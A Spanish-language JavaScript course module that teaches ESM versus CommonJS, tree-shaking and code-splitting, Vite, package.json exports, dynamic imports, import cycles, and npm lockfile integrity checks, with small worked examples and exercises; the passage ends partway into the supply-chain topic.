# Módulo 8: Módulos modernos y herramientas de build

**Objetivo:** Implementar y verificar en código o configuración práctica los mecanismos de **Módulos modernos y herramientas de build**, comprobando su comportamiento con pruebas reproducibles.

## Aprende construyendo

#### Problema de apertura
Antes de escribir una sola línea de solución sobre **ESM frente a CommonJS**, imagina que en producción aparece un fallo o cuello de botella ligado directamente a **Módulos modernos y herramientas de build**: ¿qué señal observarías primero para aislar la causa raíz sin adivinar ni romper lo que ya funciona?

#### Marco teórico y modelo mental
JavaScript es un lenguaje de **un solo hilo de ejecución** apoyado en un **Event Loop**, Call Stack, Web APIs y colas de microtareas (Promises) y macrotareas (`setTimeout`). Los objetos se enlazan por cadena de prototipos, las funciones forman clausuras (*closures*) sobre su ámbito léxico y nunca debes bloquear el hilo principal con cómputo síncrono pesado. En este módulo aplicas exactamente ese principio al trabajar con **Módulos modernos y herramientas de build**.

**Ficha conceptual (las 5 preguntas clave para Módulos modernos y herramientas de build):**

| Pregunta | Respuesta directa |
|---|---|
| **Qué es** | Modelo técnico y conjunto de mecanismos de **Módulos modernos y herramientas de build** dentro de `javascript`. |
| **Para qué sirve** | Para diseñar, implementar y depurar soluciones reales de **Módulos modernos y herramientas de build** en proyectos de javascript. |
| **De dónde sale** | De la arquitectura, especificaciones oficiales y mejores prácticas de `javascript`. |
| **Por qué se aplica aquí** | Porque dominar **Módulos modernos y herramientas de build** evita fallos silenciosos, deuda técnica y cuellos de botella en producción. |
| **Cómo se comprueba** | Ejecutando pruebas reproducibles, validando casos borde e inspeccionando la salida o métricas reales de **Módulos modernos y herramientas de build**. |


### Tema 1: ESM frente a CommonJS · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Configurar un proyecto Node.js en modo ESM mediante `"type": "module"` en `package.json` y separar el dominio (`crearGuia`) de su punto de entrada.
- Distinguir la resolución estática de `import`/`export` en ESM frente a la carga dinámica con `require` en CommonJS.
- Diagnosticar errores típicos al ejecutar módulos ESM directamente en Node, como omitir la extensión `.js` o mezclar sintaxis CommonJS y ESM.

**Problema real:** Un servicio Node.js migrado parcialmente a `import`/`export` falla al arrancar con `ERR_MODULE_NOT_FOUND` porque las rutas relativas omiten `.js`, o lanza `ReferenceError: require is not defined in ES module scope` al mezclar archivos CommonJS sin extensión `.cjs`.

**Modelo mental:** En ESM el motor V8 construye el grafo completo de módulos en tres fases antes de ejecutar código (construcción, instanciación de bindings vivos y evaluación); en CommonJS, `require()` se ejecuta de forma síncrona durante el tiempo de ejecución devolviendo una copia del objeto `module.exports`.

#### Conceptos clave
- **ESM (ECMAScript Modules):** Sistema estándar de módulos de JavaScript basado en `import`/`export` estáticos, analizable antes de la ejecución.
- **CommonJS (CJS):** Formato histórico de Node.js basado en `require()` y `module.exports`, resuelto dinámicamente en tiempo de ejecución.
- **Export nombrado:** Contrato explícito (`export function crearGuia`) que obliga al consumidor a importar el símbolo con su nombre exacto y facilita el análisis estático.

#### CÓMO FUNCIONA
```mermaid
flowchart LR
    ESM["ESM: import/export estático"] --> GRAPH["grafo analizable"] --> SHAKE["tree-shaking"]
    CJS["CommonJS: require dinámico"] --> RUNTIME["resolución al ejecutar"]
```

1. **Grafo estático en ESM (`import`/`export`):** Al ser declarativos y evaluarse antes de ejecutar el código, las herramientas de build construyen el grafo completo de dependencias de forma estática y aplican *tree-shaking* eliminando exports no utilizados.
2. **Resolución dinámica en CommonJS (`require`):** Como `require()` es una función síncrona que puede llamarse dentro de `if` o con rutas construidas en ejecución, el grafo solo se conoce al correr el programa y dificulta la poda automática.
3. **Implicación práctica:** Usar ESM en proyectos nuevos estandariza el código entre Node.js y navegadores modernos y habilita optimizaciones de empaquetado más agresivas.

#### REGLA PRÁCTICA
Para código nuevo, usa ESM (`import`/`export`): al ser estático, una herramienta de build puede analizar el grafo de dependencias antes de ejecutar nada y eliminar lo que no se usa (tree-shaking). Solo recurre a `require` dinámico de CommonJS cuando necesites decidir en tiempo de ejecución qué módulo cargar, algo que ESM no permite de forma estática.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```bash
mkdir ejemplo-esm-cjs
cd ejemplo-esm-cjs
npm init -y
mkdir src
```

```text
academia-web/
├── package.json
└── src/
    ├── dominio/
    │   └── guia.js
    └── main.js
```

```json
{
  "name": "academia-web",
  "private": true,
  "type": "module",
  "scripts": { "start": "node src/main.js" }
}
```

```js
// Export nombrado: el consumidor conoce el nombre del contrato.
export const ESTADOS = Object.freeze({ CREADA: "CREADA" });

export function crearGuia(numero) {
  // El dominio construye un objeto válido; no imprime ni lee la terminal.
  if (!numero?.trim()) throw new TypeError("numero es obligatorio");
  return { numero, estado: ESTADOS.CREADA };
}
```

```js
// La ruta incluye la extensión porque este archivo se ejecuta directamente en Node.
import { crearGuia } from "./dominio/guia.js";

const guia = crearGuia("RF-101");
console.log(guia);
```

> **Trampa común:** Importar `./dominio/guia` sin la extensión `.js` funciona en algunos bundlers pero falla en Node.js puro con `ERR_MODULE_NOT_FOUND`, porque el algoritmo de resolución ESM de Node exige rutas explícitas con extensión.

#### Ejercicio verificable 1

Si en `src/main.js` cambias `import { crearGuia } from "./dominio/guia.js"` por `const { crearGuia } = require("./dominio/guia.js")` manteniendo `"type": "module"` en `package.json`, ¿qué error lanza Node.js al ejecutar `npm start` y por qué?

**Respuesta esperada:** Lanza `ReferenceError: require is not defined in ES module scope` porque `"type": "module"` le indica a Node que interprete todos los `.js` del paquete como ESM, donde `require` no existe como variable global del módulo.

</details>

### Tema 2: Tree-shaking y code-splitting · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Diferenciar la eliminación de código muerto (*tree-shaking*) de la división en fragmentos bajo demanda (*code-splitting*) con `import()`.
- Generar un bundle de producción con Vite/Rollup y verificar en los artefactos reales que `reporteNuncaUsado` desapareció y `auditoria.js` quedó en un chunk separado.
- Medir el impacto de ambas técnicas en el tamaño del chunk inicial de la aplicación.

**Problema real:** Una aplicación web tarda varios segundos en volverse interactiva en conexiones móviles porque importa estáticamente módulos pesados de reportes y auditoría que el usuario solo abre en una pantalla secundaria, y además incluye utilidades nunca invocadas con efectos laterales ocultos que impiden al bundler descartarlas.

**Modelo mental:** Rollup recorre el árbol sintáctico (AST) desde el punto de entrada siguiendo únicamente los `import` estáticos que realmente se referencian para podar exports puros no usados (*tree-shaking*); cuando encuentra un `import()` dinámico, corta el grafo en ese borde y emite un chunk independiente que el navegador descarga solo cuando se ejecuta esa línea.

#### Conceptos clave
- **Tree-shaking:** Eliminación en tiempo de build de exports ESM no referenciados y libres de efectos laterales (*side effects*).
- **Code-splitting:** Separación del bundle en múltiples chunks para que el navegador descargue únicamente el código necesario en la carga inicial.

#### CÓMO FUNCIONA
```mermaid
flowchart LR
    SOURCE["módulos fuente"] --> SHAKE["eliminar exports no usados"] --> MAIN["chunk inicial"]
    SOURCE --> SPLIT["import dinámico"] --> LAZY["chunk bajo demanda"]
```

1. **Poda de código muerto (*tree-shaking*):** El bundler analiza los `import`/`export` estáticos desde los módulos fuente y descarta las funciones puras no referenciadas antes de construir el `chunk inicial`.
2. **División de carga (*code-splitting*):** Cada `import()` dinámico actúa como punto de corte explícito donde el bundler separa un `chunk bajo demanda` independiente del bundle principal.
3. **Impacto en velocidad de arranque:** El navegador descarga únicamente el código mínimo para mostrar la pantalla inicial y pide los chunks secundarios solo cuando el usuario realmente abre esas vistas.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```bash
mkdir ejemplo-code-splitting
cd ejemplo-code-splitting
npm init -y
mkdir src
```

```bash
npm install --save-dev vite
npm pkg set scripts.dev="vite" scripts.build="vite build"
```

```js
export function resumenDiario(entregas) {
  // Este export sí se usa y debe permanecer en el chunk inicial.
  return `Entregas del día: ${entregas.length}`;
}

export function reporteNuncaUsado() {
  // Al no importarse y no tener efectos laterales, Rollup puede eliminarlo.
  return "MARCADOR_ELIMINADO";
}
```

```js
export function abrirAuditoria() {
  // Este texto permite localizar el módulo en el chunk diferido.
  console.log("AUDITORIA_CARGADA");
}
```

```js
import { resumenDiario } from "./reportes.js";

console.log(resumenDiario([{ numero: "RF-101" }]));

document.querySelector("#auditoria").addEventListener("click", async () => {
  // import() crea un límite de carga bajo demanda para el bundler.
  const { abrirAuditoria } = await import("./auditoria.js");
  abrirAuditoria();
});
```

> **Trampa común:** Importar `auditoria.js` de forma estática en otro archivo del proyecto anula el *code-splitting*: Rollup detecta que el módulo ya es requerido al arranque y lo fusiona dentro del chunk inicial aunque mantengas el `import()` dinámico en el manejador del clic.

#### Ejercicio verificable 2

Tras ejecutar `npm run build` con el código del tema, buscas en la carpeta `dist/assets/` las cadenas `MARCADOR_ELIMINADO` y `AUDITORIA_CARGADA`. ¿En qué archivo debería aparecer cada una?

**Respuesta esperada:** `MARCADOR_ELIMINADO` no debe aparecer en ningún archivo porque `reporteNuncaUsado` no se importa y el *tree-shaking* lo elimina; `AUDITORIA_CARGADA` debe aparecer únicamente en un chunk separado del bundle principal, cargado al hacer clic en `#auditoria`.

</details>

### Tema 3: Vite y esbuild · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Crear una aplicación web con Vite desde cero y ejecutar tanto el servidor de desarrollo (`npm run dev`) como el artefacto de producción (`npm run build` + `npm run preview`).
- Explicar por qué Vite usa ESM nativo y `esbuild` en desarrollo, pero delega el empaquetado de producción a Rollup.
- Diagnosticar errores de resolución de módulos o assets al servir la aplicación en desarrollo frente a la vista previa de producción.

**Problema real:** Un equipo nota que el servidor de desarrollo tarda 40 segundos en arrancar tras añadir nuevas pantallas porque el bundler reconstruye todo el grafo en cada inicio, y al pasar a producción aparecen rutas rotas a estilos o scripts que sí funcionaban en local.

**Modelo mental:** En desarrollo, Vite sirve cada módulo ESM bajo demanda al navegador y usa `esbuild` (escrito en Go) solo para pre-empaquetar dependencias de `node_modules` y transpilar archivos individuales al vuelo; en producción, Rollup analiza el grafo entero para generar chunks minificados con hash de contenido en `dist/`.

#### Conceptos clave
- **Vite:** Herramienta de frontend que combina un servidor de desarrollo basado en ESM nativo con un pipeline de build de producción sobre Rollup.
- **esbuild:** Empaquetador y transpilador ultrarrápido escrito en Go que Vite emplea en desarrollo para pre-empaquetar dependencias y transformar sintaxis.
- **Hash de contenido:** Sufijo derivado del contenido de un asset compilado (por ejemplo `index-4a9b2c.js`) que permite caché agresiva en CDN sin servir versiones obsoletas.

#### CÓMO FUNCIONA
```mermaid
flowchart LR
    DEV["npm run dev"] --> NATIVE["ESM nativo + transformaciones esbuild"]
    BUILD["npm run build"] --> ROLLUP["Rollup"] --> DIST["dist: chunks, hash y minificación"]
```

1. **Desarrollo instantáneo (`npm run dev`):** Vite no empaqueta toda la app al arrancar; sirve los archivos como ESM nativo directamente al navegador bajo demanda y usa `esbuild` (en Go) para transpilar archivos individuales y pre-empaquetar `node_modules` en milisegundos.
2. **Empaquetado optimizado para producción (`npm run build`):** Al compilar para producción, Vite delega en `Rollup` para analizar todo el grafo, aplicar *tree-shaking*, dividir chunks, minificar y añadir *hashes* de caché en `dist/`.
3. **Por qué conviene probar siempre el build:** Como `dev` y `build` usan mecanismos distintos, verificar con `vite preview` detecta rutas rotas o imports inválidos antes de desplegar.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```bash
mkdir ejemplo-vite
cd ejemplo-vite
npm init -y
npm install -D vite
mkdir src
```

```bash
npm create vite@latest academia-web -- --template vanilla
cd academia-web
npm install
```

```js
import "./style.css";

const entregas = [
  { numero: "RF-101", estado: "CREADA" },
  { numero: "RF-102", estado: "EN_RUTA" },
];

// map transforma datos del dominio en elementos visuales independientes.
const elementos = entregas
  .map(({ numero, estado }) => `<li><strong>${numero}</strong> — ${estado}</li>`)
  .join("");

document.querySelector("#app").innerHTML = `
  <main>
    <h1>Academia</h1>
    <p>Entregas activas</p>
    <ul>${elementos}</ul>
  </main>
`;
```

```bash
npm run dev
```

```bash
npm run build
npm run preview
```

**Trampa común:** Dar por válida la aplicación solo porque funciona con `npm run dev` sin probar `npm run build` y `npm run preview`; los errores de rutas públicas, imports dinámicos no analizables o variables de entorno solo suelen aflorar en el bundle generado por Rollup.

#### Ejercicio verificable 3

¿Por qué `npm run dev` arranca casi al instante incluso cuando el proyecto crece en número de módulos, mientras que `npm run build` tarda proporcionalmente al tamaño total del código?

**Respuesta esperada:** Porque en desarrollo Vite no empaqueta toda la aplicación antes de arrancar: sirve los archivos ESM al navegador solo cuando una ruta los solicita; en `npm run build`, Rollup debe recorrer, optimizar, minificar y dividir todo el grafo para producir `dist/`.

</details>

### Tema 4: package.json — exports, type y scripts · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Configurar `"type"`, `"scripts"` y `"exports"` en `package.json` con un contrato claro entre el paquete y sus consumidores.
- Encapsular rutas internas de una librería mediante el mapa `"exports"` para exponer únicamente los puntos de entrada públicos.
- Ejecutar verificaciones reproducibles con `npm run check` y diagnosticar errores de JSON inválido o subrutas no exportadas.

**Problema real:** Un consumidor importa directamente un archivo interno (`@academia/dominio/src/interno.js`) que el equipo de mantenimiento refactoriza semanas después, rompiendo la compilación de varios proyectos porque el paquete nunca restringió su API pública en `package.json`.

**Modelo mental:** `package.json` actúa como manifiesto de resolución para Node.js y los bundlers: `"type"` fija el modo de parseo de los `.js`, `"exports"` crea una frontera estricta que bloquea cualquier subruta no declarada con `ERR_PACKAGE_PATH_NOT_EXPORTED`, y `"scripts"` estandariza los comandos que ejecutan desarrolladores y CI.

#### Conceptos clave
- **Mapa `exports`:** Campo de `package.json` que define explícitamente qué subrutas puede importar un consumidor externo y oculta los archivos internos del paquete.
- **`"type": "module"`:** Declaración del manifiesto que hace que Node.js interprete todos los archivos `.js` del alcance del paquete como ESM.
- **Contrato de scripts:** Conjunto de comandos declarados en `"scripts"` (`dev`, `build`, `preview`, `check`) que garantizan la misma forma de construir y validar el proyecto en cualquier máquina.

#### CÓMO FUNCIONA
```mermaid
flowchart LR
    TYPE["type: formato de módulos"] --> NODE["interpretación de .js"]
    EXPORTS["exports: API pública"] --> CONSUMER["consumidores permitidos"]
    SCRIPTS["scripts: tareas repetibles"] --> TEAM["equipo y CI"]
```

1. **Formato de módulos con `"type"`:** Declarar `"type": "module"` indica a Node.js que interprete todos los archivos `.js` del paquete como ES Modules en vez de CommonJS.
2. **Frontera pública estricta con `"exports"`:** El campo `exports` define los únicos puntos de entrada permitidos; cualquier consumidor que intente importar un archivo interno no listado recibe `ERR_PACKAGE_PATH_NOT_EXPORTED`, protegiendo tus refactors internos.
3. **Automatización reproducible con `"scripts"`:** Centralizar `dev`, `build` y `test` en `scripts` garantiza que todo el equipo y los runners de CI ejecuten exactamente los mismos comandos.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```bash
mkdir ejemplo-package-exports
cd ejemplo-package-exports
npm init -y
mkdir src
```

```json
{
  "name": "academia-web",
  "private": true,
  "type": "module",
  "scripts": {
    "dev": "vite",
    "build": "vite build",
    "preview": "vite preview",
    "check": "npm run build"
  },
  "devDependencies": { "vite": "^7.0.0" }
}
```

```json
{
  "name": "@academia/dominio",
  "type": "module",
  "exports": {
    ".": "./src/index.js",
    "./estados": "./src/estados.js"
  }
}
```

```bash
npm run check
```

**Trampa común:** Añadir `"exports"` a una librería y olvidar incluir el punto de entrada raíz `"."` o declarar una coma final inválida en `package.json`; en el primer caso `import "@academia/dominio"` fallará con `ERR_PACKAGE_PATH_NOT_EXPORTED` y en el segundo `npm` abortará al parsear el JSON.

#### Ejercicio verificable 4

Dado el `package.json` de `@academia/dominio` del ejemplo (con `"exports"` definiendo solo `"."` y `"./estados"`), ¿qué sucede si otro paquete intenta ejecutar `import { crearGuia } from "@academia/dominio/src/guia.js"`?

**Respuesta esperada:** Node.js y el bundler rechazan la importación con el error `ERR_PACKAGE_PATH_NOT_EXPORTED`, porque el campo `"exports"` bloquea el acceso a cualquier archivo interno que no esté listado explícitamente en el mapa.

</details>

### Tema 5: import() dinámico e import.meta · Avanzado · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Cargar módulos bajo demanda con `import()` dinámico y gestionar estados de carga, bloqueo de clics repetidos y recuperación ante fallos de red.
- Resolver rutas a recursos relativos al módulo actual usando `new URL("./datos/catalogo.json", import.meta.url)` sin depender del directorio de trabajo ni de la ruta HTML.
- Integrar una funcionalidad opcional (`abrirAuditoria`) que no penaliza el arranque de la aplicación.

**Problema real:** Un módulo intenta cargar `./datos/catalogo.json` usando una ruta relativa como cadena simple (`fetch("./datos/catalogo.json")`), lo que funciona en `/` pero devuelve 404 cuando el usuario navega a una subruta como `/entregas/RF-101`, y un error de red al hacer `import()` deja el botón deshabilitado de forma permanente.

**Modelo mental:** `import()` es una expresión que devuelve una `Promise` resuelta con el objeto de espacio de nombres del módulo cuando el chunk termina de descargarse y evaluarse; `import.meta.url` expone la URL absoluta del archivo donde vive el código actual, permitiendo que `new URL(relativa, import.meta.url)` sea estable en cualquier ruta y detectable por Vite para empaquetar el asset.

#### Conceptos clave
- **`import()` dinámico:** Expresión asíncrona que solicita y evalúa un módulo en tiempo de ejecución devolviendo una promesa con sus exports.
- **`import.meta.url`:** Metadato estándar de ESM que contiene la URL absoluta del módulo actual tanto en navegadores como en Node.js.
- **Recuperación de UI ante rechazo:** Manejo del bloque `catch` que informa al usuario y reactiva el control (`boton.disabled = false`) cuando falla la descarga del chunk.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```bash
mkdir ejemplo-import-dinamico
cd ejemplo-import-dinamico
npm init -y
mkdir src
```

```js
export function abrirAuditoria(contenedor) {
  // El módulo opcional recibe explícitamente el nodo donde debe renderizar.
  contenedor.textContent = "Auditoría cargada para RF-101";
}

export const rutaCatalogo = new URL("./datos/catalogo.json", import.meta.url);
```

```js
const boton = document.querySelector("#auditoria");
const estado = document.querySelector("#estado-auditoria");

boton.addEventListener("click", async () => {
  boton.disabled = true;
  estado.textContent = "Cargando auditoría…";

  try {
    // El navegador solicita este chunk únicamente al ejecutar import().
    const { abrirAuditoria } = await import("./auditoria.js");
    abrirAuditoria(estado);
  } catch (error) {
    console.error("No se pudo cargar auditoría", error);
    estado.textContent = "Auditoría no disponible. Intenta de nuevo.";
    boton.disabled = false;
  }
});
```

```bash
npm run dev
npm run build
```

**Trampa común:** Deshabilitar el botón antes del `await import(...)` y olvidar rehabilitarlo dentro del `catch`; si la conexión se corta momentáneamente al descargar el chunk diferido, el usuario queda sin posibilidad de reintentar sin recargar toda la página.

#### Ejercicio verificable 5

En `src/main.js`, ¿por qué `boton.disabled = false` está dentro del `catch` y no en un `finally`? ¿Qué ocurriría si la carga tiene éxito y el usuario vuelve a pulsar el botón?

**Respuesta esperada:** Al poner `boton.disabled = false` solo en `catch`, si la carga falla el usuario puede reintentar, mientras que si tiene éxito el botón permanece deshabilitado evitando disparar `abrirAuditoria` de forma repetida e innecesaria sobre una auditoría ya cargada.

</details>

### Tema 6: Webpack, Rollup y Babel/SWC · Avanzado · 45 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Separar las responsabilidades de servidor de desarrollo, bundler de producción y transpilador de sintaxis entre Vite, Rollup, Webpack, Babel y SWC.
- Documentar una decisión arquitectónica (ADR) basada en criterios observables en lugar de preferencias subjetivas.
- Medir de forma repetible la cantidad de chunks y el peso total en bytes de `dist/assets/` mediante un script Node.js.

**Problema real:** Un equipo migra de bundler por moda sin medir antes ni después, duplicando la complejidad de configuración (Babel + Webpack manual) cuando el cuello de botella real era una librería pesada sin dividir en chunks.

**Modelo mental:** El pipeline moderno divide el trabajo en tres capas: transpilación de sintaxis (Babel, SWC o esbuild), resolución y empaquetado del grafo de módulos (Rollup o Webpack) y orquestación de desarrollo rápido (Vite); evaluar una herramienta requiere medir tiempo de build, número de chunks y bytes emitidos sobre el mismo código fuente.

#### Conceptos clave
- **ADR (Architecture Decision Record):** Documento breve que registra el contexto, las alternativas evaluadas, la decisión tomada y sus consecuencias medibles.
- **Bundler:** Herramienta (como Rollup o Webpack) que recorre el grafo de dependencias y genera los artefactos optimizados para producción.
- **Transpilador:** Compilador fuente a fuente (como Babel, SWC o esbuild) que traduce sintaxis moderna o TypeScript a JavaScript compatible con los entornos objetivo.

#### CÓMO FUNCIONA
```mermaid
flowchart TD
    NEED{"Necesidad principal"}
    NEED -->|"aplicación nueva"| VITE["Vite: desarrollo + build"]
    NEED -->|"biblioteca"| ROLLUP["Rollup"]
    NEED -->|"proyecto legado configurable"| WEBPACK["Webpack"]
    NEED -->|"transformar sintaxis"| TRANSFORM["Babel / SWC / esbuild"]
```

1. **Orquestación moderna para aplicaciones (`Vite`):** Si inicias una aplicación web nueva, Vite combina servidor de desarrollo rápido sobre ESM nativo con builds de producción listos sin configuración manual extensa.
2. **Empaquetado especializado (`Rollup` vs `Webpack`):** Para publicar una biblioteca limpia con múltiples formatos y *tree-shaking* preciso destaca `Rollup`, mientras `Webpack` sigue siendo la opción cuando mantienes un proyecto legado con plugins y loaders muy personalizados.
3. **Capa de transformación de sintaxis:** Herramientas como `Babel`, `SWC` y `esbuild` se encargan específicamente de transpilar TypeScript, JSX o sintaxis moderna a JavaScript compatible con tu objetivo.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```bash
mkdir ejemplo-build-tools
cd ejemplo-build-tools
npm init -y
mkdir src
```

```md
# ADR-001: herramienta de build del proyecto

## Contexto
La aplicación usa ESM, carga diferida y necesita desarrollo rápido.

## Alternativas
- Vite: servidor de desarrollo y build de aplicación.
- Webpack: ecosistema maduro y configuración granular.
- Rollup directo: control fino para bibliotecas.

## Decisión
Mantener Vite mientras soporte navegadores, plugins y despliegue requeridos.

## Consecuencias
Aceptamos su convención y mediremos build, chunks y compatibilidad en CI.
```

```js
import { readdir, stat } from "node:fs/promises";

const carpeta = new URL("../dist/assets/", import.meta.url);
const archivos = await readdir(carpeta);
const tamanos = await Promise.all(
  archivos.map(async (archivo) => (await stat(new URL(archivo, carpeta))).size),
);

// Una medición repetible es evidencia; una impresión subjetiva no lo es.
console.log({ chunks: archivos.length, bytes: tamanos.reduce((a, b) => a + b, 0) });
```

```bash
npm run build
node scripts/medir-build.js
```

**Trampa común:** Confundir el rol de un transpilador (Babel/SWC) con el de un bundler (Rollup/Webpack): transpilar archivos de forma aislada no resuelve *tree-shaking* ni *code-splitting* entre módulos, y medir el rendimiento solo por percepción visual oculta regresiones de peso en `dist/assets/`.

#### Ejercicio verificable 6

En `scripts/medir-build.js`, ¿por qué se utiliza `Promise.all(archivos.map(...))` junto con `new URL("../dist/assets/", import.meta.url)` en lugar de leer los tamaños secuencialmente con una ruta relativa como `"./dist/assets"`?

**Respuesta esperada:** `new URL(..., import.meta.url)` garantiza que la ruta a `dist/assets/` funcione sin importar desde qué directorio se invoque `node`, y `Promise.all` consulta los metadatos (`stat`) de todos los chunks en paralelo para obtener la suma total de bytes más rápido.

</details>

### Tema 7: Módulos ES a fondo: top-level await, ciclos de importación e import maps · Avanzado · 45 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Utilizar *top-level `await`* en un módulo `.mjs` para cargar configuración asíncrona antes de que los módulos consumidores continúen su evaluación.
- Explicar cómo funcionan los *live bindings* de ESM en dependencias circulares (`a.mjs` ↔ `b.mjs`) y por qué leer un import dentro de una función evita errores de inicialización.
- Ejecutar módulos ES nativos en Node.js usando la extensión `.mjs` sin modificar `package.json`.

**Problema real:** Dos módulos que se importan mutuamente fallan en producción con `ReferenceError: Cannot access 'nombreA' before initialization` porque uno lee el valor importado en el nivel superior antes de que el otro haya terminado de evaluar sus `const`.

**Modelo mental:** En ESM las importaciones no son copias sino enlaces vivos (*live bindings*) a la memoria del módulo exportador; si un módulo usa *top-level `await`*, V8 pausa la evaluación de todos sus dependientes hasta que la promesa se resuelva, y en un ciclo de importación las declaraciones `function` se elevan durante la instanciación mientras que las `const` permanecen en la Zona Muerta Temporal (TDZ) hasta que se evalúa su línea.

#### Conceptos clave
- **Top-level `await`:** Capacidad de usar `await` directamente en el cuerpo principal de un módulo ES, convirtiendo su evaluación en asíncrona para todo módulo que lo importe.
- **Live binding (enlace vivo):** Vínculo directo de solo lectura entre un `import` y la variable exportada, cuyo valor refleja el estado actual tras la evaluación.
- **Ciclo de importación:** Relación en la que el módulo A importa a B y B importa a A; es seguro solo si los valores `const`/`let` se leen después de la evaluación (por ejemplo, dentro de funciones).

#### CÓMO FUNCIONA
```mermaid
flowchart LR
    M["main.mjs"] --> C["config.mjs<br/>top-level await"]
    M --> A["a.mjs"]
    A --> B["b.mjs"]
    B -. "ciclo: lee a.mjs solo dentro de funciones" .-> A
    C --> J["config.json"]
```

1. **Bloqueo ordenado con *top-level `await`*:** Cuando `main.mjs` importa `config.mjs` y este usa `await readFile(...)` en el nivel superior, V8 pausa la evaluación de `main.mjs` hasta que `config.json` se haya leído y parseado.
2. **Enlaces vivos en ciclos (`a.mjs` ↔ `b.mjs`):** En ESM las importaciones son *live bindings*; si `b.mjs` lee un `export const` de `a.mjs` en el nivel superior antes de que `a.mjs` termine su inicialización, falla en la TDZ.
3. **Resolución segura de ciclos:** Diferir la lectura de los símbolos importados dentro de funciones en `b.mjs` garantiza que, al invocarse, ambos módulos ya finalizaron su inicialización y los enlaces vivos contienen sus valores reales.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```json
{ "region": "bogota" }
```

```js
import { readFile } from 'node:fs/promises';

// Top-level await: quien importe este módulo espera a que el archivo se lea.
const texto = await readFile(new URL('./config.json', import.meta.url), 'utf8');
export const config = JSON.parse(texto);
```

```js
import { nombreB } from './b.mjs';

export const nombreA = 'A';
export function saludar() {
  return `A conoce a ${nombreB()}`;
}
```

```js
import { nombreA } from './a.mjs';

export function nombreB() {
  return 'B';
}

// Seguro: nombreA se lee cuando alguien llama la función, no durante la carga.
export function quienEsA() {
  return nombreA;
}
```

```js
import { config } from './config.mjs';
import { saludar } from './a.mjs';
import { quienEsA } from './b.mjs';

console.log(`Región: ${config.region}`);
console.log(saludar());
console.log(`B lee a A después de evaluar: ${quienEsA()}`);
```

**Trampa común:** Leer `nombreA` en el nivel superior de `b.mjs` (por ejemplo `console.log(nombreA)`) cuando `a.mjs` importó a `b.mjs` primero; como `const nombreA = 'A'` todavía no se ha evaluado, V8 lanza `ReferenceError: Cannot access 'nombreA' before initialization` (TDZ).

#### Ejercicio verificable 7

Si en `b.mjs` añades `export const copia = nombreA;` en el nivel superior y ejecutas `node main.mjs`, ¿por qué falla mientras que `quienEsA()` funciona correctamente?

**Respuesta esperada:** Falla con `ReferenceError` porque `main.mjs` importa `a.mjs`, que evalúa `b.mjs` antes de ejecutar la línea `export const nombreA = 'A'`; en ese instante `nombreA` está en la TDZ, mientras que `quienEsA()` solo lee el *live binding* cuando se invoca después de que ambos módulos ya terminaron de evaluarse.

</details>

### Tema 8: Cadena de suministro npm: lockfile, integridad y paquetes alterados · Avanzado · 45 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos

Al finalizar este tema podrás:

- Explicar cómo `package-lock.json` registra hashes criptográficos (`sha512-...`) para garantizar que cada instalación descargue exactamente los mismos bytes.
- Reproducir localmente la verificación de integridad que realiza `npm ci` usando `node:crypto` sobre un paquete legítimo y uno alterado.
- Identificar por qué un fallo `EINTEGRITY` protege contra compromisos en la cadena de suministro y cuándo usar `npm ci` en lugar de `npm install`.

**Problema real:** Un pipeline de CI ejecuta `npm install` sin respetar el lockfile o ignora un cambio inesperado de hash tras un compromiso en un registro de paquetes, empaquetando en producción código malicioso inyectado que exfiltra credenciales del navegador.

**Modelo mental:** Un hash SHA-512 actúa como huella digital determinista de cada archivo `.tgz` en `package-lock.json`; al ejecutar `npm ci`, el gestor recalcula el hash de los bytes descargados y aborta inmediatamente con `EINTEGRITY` si un solo byte difiere respecto al lockfile versionado en el repositorio.

#### Conceptos clave
- **Lockfile (`package-lock.json`):** Archivo determinista que fija versiones exactas, árbol resuelto y hashes de integridad de todas las dependencias directas y transitivas.
- **Integridad SRI (`sha512-...`):** Resumen criptográfico en formato Subresource Integrity usado por npm para comprobar que un paquete no fue modificado tras su registro.
- **`npm ci`:** Comando de instalación limpia diseñado para CI y producción que borra `node_modules`, exige `package-lock.json` y falla si existe cualquier discrepancia de versiones o integridad.

#### CÓMO FUNCIONA
```mermaid
flowchart LR
    P["npm publish<br/>rutas-util 1.0.0"] --> R["Registro npm"]
    R -->|.tgz| I["npm ci"]
    L["package-lock.json<br/>integrity sha512-..."] --> I
    I -->|hash coincide| OK["instala"]
    I -->|hash distinto| NO["rechaza: EINTEGRITY"]
```

1. **Registro de huella criptográfica:** Cuando se publica `rutas-util 1.0.0` en el registro npm, la primera instalación graba en `package-lock.json` su resumen criptográfico exacto (`integrity: sha512-...`).
2. **Verificación determinista en `npm ci`:** En cada build de CI, `npm ci` descarga el `.tgz` del registro, recalcula su hash SHA-512 y lo compara byte a byte contra el valor congelado en `package-lock.json`.
3. **Bloqueo ante alteración (`EINTEGRITY`):** Si el hash coincide, instala el paquete; si un solo byte fue alterado en el registro o en tránsito, `npm ci` rechaza la instalación con `EINTEGRITY` deteniendo el ataque a la cadena de suministro.

</details>

<details>
